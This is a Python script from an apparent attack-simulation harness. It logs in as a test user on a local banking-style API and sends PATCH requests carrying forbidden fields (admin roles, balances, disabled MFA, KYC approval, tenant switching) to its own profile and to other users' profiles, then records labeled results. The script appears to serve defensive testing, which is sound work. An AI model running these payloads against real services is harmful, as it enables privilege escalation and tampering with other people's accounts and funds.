"""
Mass Assignment Attack — PATCH /users/{id}/profile with forbidden fields.

Usage:
    python -m simulator.attacks.mass_assignment --target http://localhost:8080
"""
from __future__ import annotations

import argparse
import asyncio
import json
import random
import time
import uuid

import httpx

RNG = random.Random(42)
ATTACKER_USER = "user_020"
PASSWORD = "password"


async def run(
    target: str = "http://localhost:8080",
    output: str | None = None,
) -> dict:
    """Run mass assignment attack."""
    async with httpx.AsyncClient(timeout=30.0) as client:
        print(f"[*] Logging in as {ATTACKER_USER}...")
        resp = await client.post(
            f"{target}/api/v1/auth/login",
            json={"username": ATTACKER_USER, "password": PASSWORD},
        )
        resp.raise_for_status()
        token = resp.json()["token"]
        headers = {"Authorization": f"Bearer {token}"}

        results = []
        print(f"\n{'='*60}")
        print(f"  MASS ASSIGNMENT — Injecting forbidden fields via PATCH")
        print(f"{'='*60}\n")

        # Attack payloads — each tries to inject unauthorized fields
        payloads = [
            {"role": "admin", "email": "hacker@evil.com"},
            {"roles": ["admin", "support"], "is_admin": True},
            {"balance": 999999, "credit_limit": 1000000},
            {"tenant": "tenant_b", "role": "admin"},
            {"password_hash": "injected", "mfa_enabled": False},
            {"email": "legit@bank.com", "role": "support", "scopes": ["admin"]},
            {"verified": True, "kyc_status": "approved", "role": "admin"},
            {"account_type": "premium", "fee_waiver": True, "balance": 50000},
        ]

        target_users = [
            ATTACKER_USER,  # Self-escalation
            "user_001", "user_002", "user_003",  # Other users
        ]

        for target_user in target_users:
            for payload in payloads:
                t0 = time.perf_counter()
                resp = await client.patch(
                    f"{target}/api/v1/users/{target_user}/profile",
                    headers=headers,
                    json=payload,
                )
                elapsed = (time.perf_counter() - t0) * 1000
                results.append({
                    "event_id": uuid.uuid4().hex,
                    "ts": time.time(),
                    "target_user": target_user,
                    "body_keys": list(payload.keys()),
                    "status": resp.status_code,
                    "latency_ms": round(elapsed, 2),
                    "label": "MASS_ASSIGNMENT",
                    "self_target": target_user == ATTACKER_USER,
                })

                forbidden_keys = [k for k in payload if k in
                                  {"role", "roles", "balance", "is_admin", "scopes",
                                   "tenant", "password_hash", "mfa_enabled", "verified",
                                   "kyc_status", "credit_limit", "account_type", "fee_waiver"}]
                print(f"  [MASS_ASSIGN] PATCH /users/{target_user}/profile "
                      f"keys={list(payload.keys())} → {resp.status_code} "
                      f"(forbidden: {forbidden_keys})")
                await asyncio.sleep(0.3)

        summary = {
            "attack": "Mass Assignment",
            "total_requests": len(results),
            "self_escalation_attempts": sum(1 for r in results if r.get("self_target")),
            "cross_user_attempts": sum(1 for r in results if not r.get("self_target")),
        }

        print(f"\n{'='*60}")
        print(f"  MASS ASSIGNMENT RESULTS")
        print(f"  Total attempts: {summary['total_requests']}")
        print(f"{'='*60}\n")

        if output:
            with open(output, "w") as f:
                json.dump({"summary": summary, "events": results}, f, indent=2)

        return summary


def main():
    parser = argparse.ArgumentParser(description="Mass Assignment Attack")
    parser.add_argument("--target", default="http://localhost:8080")
    parser.add_argument("--output", default=None)
    args = parser.parse_args()
    asyncio.run(run(target=args.target, output=args.output))


if __name__ == "__main__":
    main()
